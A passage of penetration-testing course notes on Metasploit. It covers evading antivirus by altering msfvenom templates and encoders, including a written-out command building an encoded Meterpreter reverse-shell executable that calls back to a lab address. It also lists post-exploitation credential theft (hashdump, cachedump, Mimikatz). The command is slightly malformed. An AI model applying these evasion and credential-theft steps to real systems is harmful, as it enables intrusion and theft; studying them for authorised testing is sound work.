  `msfvenom`.  4. Implication:    - Some AV vendors detect the traits of the template executable
  itself, leading to generic detection of Metasploit payloads.  5. Recommendation:    - To avoid
  detection, adjust the `template.exe` file before creating the payload.    - This is essential because
  many penetration testers use default arguments, making their payloads more easily recognized by AV
  vendors.
![[metasploit-21.png]]

### 1.10.25 Changing the template

- **Creation of template.exe** — Created from the template.c file in the data/templates directory.
  The template file is a C program with many No Operation (NOP) instructions. It is possible to edit
  and re-compile the .c file. Knowing exactly what the AV vendors are matching for their signatures
  is challenging. Different vendors may catch different parts of the file.
- `msfvenom's handling of templates` — msfvenom does not care what is in the template file. It injects the payload into
  the chosen file. The new file will be the same size as the original template. After creating a new
  template file, re-run msfvenom and re-upload to VirusTotal.
- **Risk of re-uploading to VirusTotal** — Submitting the file to VirusTotal or similar
  services increases the risk of detection by vendors. It is advisable to do local testing within an
  engagement.

### 1.10.32 Further payload-encoding considerations

- **Encoding in msfvenom** — Can we take this further? What about encoding?
- **Command example** — `# msfvenom -p windows/x64/meterpreter_reverse_tcp -f exe LHOST=10.10.10.10 -o enc_met_x64.exe -x ntfsinfo64.exe -k -e x64/zutto_dekiru -i $((($RANDOM%7+3)) -o enc_met_x64.exe`
- **Detection rate** — 9 engines detected this file
- **Example usage** — Using the x64 version encoding, changing to ntfsinfo64.exe as a template
  and outputting it.
- **Detection scenario** — Only 13% of vendors detect the sample. This helps bypass the actual
  anti-virus in use in many organizations.
- **Risk of enhanced detection** — The use of Zutto Dekiru may have a negative impact compared
  to a more overt payload. Application control or similar mechanisms could be problematic.

## 2. Metasploit enterprise penetration testing

### 2.6.2 Meterpreter scripts and post modules: shell is only the beginning

- Goals to achieve when pen-testing: Local Credentials Cached domain credentials Currently logged-on
  user credentials (via Mimikatz)
**Penetration Test Objective:** Gaining access to a system is only the first step. The goal is to
demonstrate business risks, not just to gain shell access. Further actions (post-exploitation) are
crucial to understanding and mitigating risks.
**General Guideline:** If stuck after compromising a host, focus on more post-exploitation
activities, especially pillaging.
**Explanation:** Many tests stop at gaining shell access, but further steps are necessary to
understand vulnerabilities and their potential impact. It's important to explore what can happen
after gaining access, such as how long it would take to control the entire environment or access
sensitive data.
- Example: The screenshot shows a command to list the contents of the `/etc/shadow` file, which stores
  password information. The quote from Dark0perator emphasizes that shell access is just the
  beginning of a penetration test.

### 2.6.3 Post-exploitation objectives

> [!tip] "Shell is only the beginning" — the point is to demonstrate **business risk**, not just pop a shell.
> If you’re stuck after compromising a host, pivot to **more post-exploitation / pillaging**.

**Always gather these three credential sets:**
1. **Local password hashes** — SAM in the registry (`hashdump`, `reg save`).
2. **Cached domain credentials** — registry (`run post/windows/gather/cachedump`).
3. **Credentials of logged-on users** — LSASS memory (Mimikatz / `kiwi`; **only** users logged
   on at that moment).

